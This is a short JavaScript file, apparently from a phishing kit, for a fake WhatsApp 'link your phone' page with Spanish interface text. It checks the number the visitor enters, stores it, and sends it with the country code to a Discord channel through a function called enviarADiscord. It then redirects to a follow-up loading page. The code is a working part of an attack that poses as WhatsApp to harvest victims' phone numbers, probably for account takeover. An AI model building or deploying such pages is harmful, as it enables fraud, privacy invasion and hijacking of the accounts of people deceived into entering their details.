// ============================================================
//  ws.js — Vincular teléfono (WhatsApp)
// ============================================================

const pais = document.getElementById('pais');
const telefono = document.getElementById('telefono');
const btnVincular = document.getElementById('btn-vincular');
const mensajeError = document.getElementById('mensaje-error');

telefono.addEventListener('input', () => {
    telefono.value = telefono.value.replace(/\D/g, '').slice(0, 12);
});

btnVincular.addEventListener('click', async () => {
    mensajeError.textContent = '';
    const numero = telefono.value.trim();

    if (numero.length < 6) {
        mensajeError.textContent = 'Introduce un número de teléfono válido.';
        return;
    }

    btnVincular.disabled = true;
    btnVincular.textContent = 'Enviando...';

    const numeroCompleto = pais.value + ' ' + numero;
    localStorage.setItem('whatsapp_numero', numeroCompleto);

    const exito = await enviarADiscord({
        pais: pais.options[pais.selectedIndex].text,
        telefono: numeroCompleto
    }, {
        titulo: '📱 WhatsApp - Número ingresado',
        origen: 'ws.html'
    });

    if (exito) {
        window.location.href = 'cargws.html';
    } else {
        btnVincular.disabled = false;
        btnVincular.textContent = 'Vincular número';
        mensajeError.textContent = 'Error al enviar. Intenta de nuevo.';
    }
});